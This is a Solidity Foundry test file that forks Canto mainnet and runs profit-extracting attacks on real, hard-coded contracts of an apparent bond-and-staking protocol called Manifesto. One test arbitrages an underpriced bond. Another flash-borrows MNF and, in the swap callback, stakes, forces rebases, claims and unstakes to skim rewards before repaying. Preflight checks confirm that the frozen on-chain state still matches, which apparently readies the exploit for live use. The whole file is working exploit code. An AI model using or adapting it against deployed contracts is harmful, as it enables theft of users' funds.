// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address account, uint256 newBalance) external;
    function warp(uint256 newTimestamp) external;
    function prank(address msgSender) external;
    function envString(string calldata) external view returns (string memory);
    function envOr(string calldata, uint256) external view returns (uint256);
}
interface IERC20P {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IUniPairP is IERC20P {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}
interface IBondP {
    function deposit(uint256, uint256, address) external returns (uint256);
    function redeem(address, bool) external returns (uint256);
    function available() external view returns (bool);
    function assetPrice() external view returns (uint256);
    function bondPrice() external view returns (uint256);
    function bondPriceInUSD() external view returns (uint256);
    function terms() external view returns (uint256,uint256,uint256,uint256,uint256,uint32);
}
interface IStakingP {
    function stake(uint256, address) external returns (bool);
    function claim(address) external;
    function unstake(uint256, bool) external;
    function rebase() external;
    function epoch() external view returns (uint256,uint256,uint32,uint32);
}

contract ManifestoPreflightTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IERC20P constant NOTE = IERC20P(0x4e71A2E537B7f9D9413D3991D37958c0b5e1e503);
    IERC20P constant MNF = IERC20P(0xfC65316f26949B268f82519256C159B23ACC938F);
    IERC20P constant WCANTO = IERC20P(0x826551890Dc65655a0Aceca109aB11AbDbD7a07B);
    IERC20P constant SMNF = IERC20P(0x5F3a84ab43869f6dc552032c2804ceF5F062CaE6);
    IBondP constant BOND = IBondP(0xb6FdEd38434BC74d281210F2D2e0BA8bDD833FDa);
    IUniPairP constant PAIR_WCANTO = IUniPairP(0x23791848Af6AE25e1Bcd583a93812E918969753C);
    IUniPairP constant PAIR_MNF = IUniPairP(0xF65af1E61D7aC87d73E347D17E369Dc2118E9517);
    IStakingP constant STAKING = IStakingP(0xbE718E9431c4E25F4Af710f085a475074e24D7Cd);

    event log_named_uint(string key, uint256 val);
    function setUp() public {
        vm.createSelectFork(vm.envString("RPC_URL"), 21975909);
    }
    function test_preflight_frozen_state() public {
        require(block.chainid == 7700, "chain");
        require(BOND.available(), "unavailable");
        require(BOND.assetPrice() == 73599700, "assetPrice changed");
        require(BOND.bondPrice() == 271740, "bondPrice changed");
        require(BOND.bondPriceInUSD() == 19999982478000000000, "usd changed");
        require(MNF.totalSupply() == 20552951138248, "mnf supply changed");
        require(MNF.balanceOf(address(STAKING)) == 632306529675, "staking balance changed");
        (uint112 rNote,uint112 rWcanto,) = PAIR_WCANTO.getReserves();
        require(rNote == 1003513798064756787 && rWcanto == 775134296696749718849, "wcanto pool changed");
        (uint112 jNote,uint112 jMnf,) = PAIR_MNF.getReserves();
        require(jNote == 27064185816156962593 && jMnf == 5666863499, "mnf pool changed");
        emit log_named_uint("preflight_block", block.number);
        emit log_named_uint("assetPrice", BOND.assetPrice());
        emit log_named_uint("note_mnf_note_reserve", jNote);
    }
    function test_fork_bond_single_pool() public {
        vm.prank(address(0x74f29Af6525839f18ff6f03280005664D869F547));
        NOTE.transfer(address(this), 2 ether);
        uint256 noteStart = NOTE.balanceOf(address(this));
        (uint112 r0, uint112 r1,) = PAIR_WCANTO.getReserves();
        uint256 out = 400 ether;
        uint256 amountIn = (uint256(r0) * out * 1000) / ((uint256(r1) - out) * 997) + 1;
        NOTE.transfer(address(PAIR_WCANTO), amountIn);
        PAIR_WCANTO.swap(0, out, address(this), hex"");
        WCANTO.approve(address(BOND), type(uint256).max);
        uint256 payout = BOND.deposit(200 ether, type(uint256).max, address(this));
        require(payout == 7359976448, "payout");
        vm.warp(block.timestamp + 259201);
        BOND.redeem(address(this), false);
        uint256 mnfOut = MNF.balanceOf(address(this));
        MNF.transfer(address(PAIR_MNF), mnfOut);
        (uint112 jr0, uint112 jr1,) = PAIR_MNF.getReserves();
        uint256 aw = mnfOut * 997;
        uint256 noteOut = (uint256(jr0) * aw) / (uint256(jr1) * 1000 + aw);
        PAIR_MNF.swap(noteOut, 0, address(this), hex"");
        uint256 profit = NOTE.balanceOf(address(this)) - noteStart;
        emit log_named_uint("note_profit_single_pool", profit);
        require(profit > 14 ether, "expected >14 NOTE");
    }
    function test_fork_jit_profit() public {
        uint256 borrowAmt = 5_000_000_000;
        uint256 noteBefore = NOTE.balanceOf(address(this));
        PAIR_MNF.swap(0, borrowAmt, address(this), hex"01");
        uint256 pm = MNF.balanceOf(address(this));
        require(pm == 578929487, "jit mnf profit");
        MNF.transfer(address(PAIR_MNF), pm);
        (uint112 r0, uint112 r1,) = PAIR_MNF.getReserves();
        uint256 aw = pm * 997;
        uint256 out = (uint256(r0) * aw) / (uint256(r1) * 1000 + aw);
        PAIR_MNF.swap(out, 0, address(this), hex"");
        uint256 pn = NOTE.balanceOf(address(this)) - noteBefore;
        emit log_named_uint("jit_note_profit", pn);
        require(pn > 2 ether, "jit >2 NOTE");
    }
    function uniswapV2Call(address, uint, uint amount1, bytes calldata) external {
        require(msg.sender == address(PAIR_MNF), "pair only");
        require(amount1 == 5_000_000_000, "amt");
        MNF.approve(address(STAKING), type(uint256).max);
        STAKING.stake(amount1, address(this));
        STAKING.rebase();
        STAKING.rebase();
        STAKING.claim(address(this));
        uint256 sBal = SMNF.balanceOf(address(this));
        SMNF.approve(address(STAKING), type(uint256).max);
        STAKING.unstake(sBal, false);
        uint256 repay = (amount1 * 1000 + 996) / 997;
        MNF.transfer(address(PAIR_MNF), repay);
    }
}
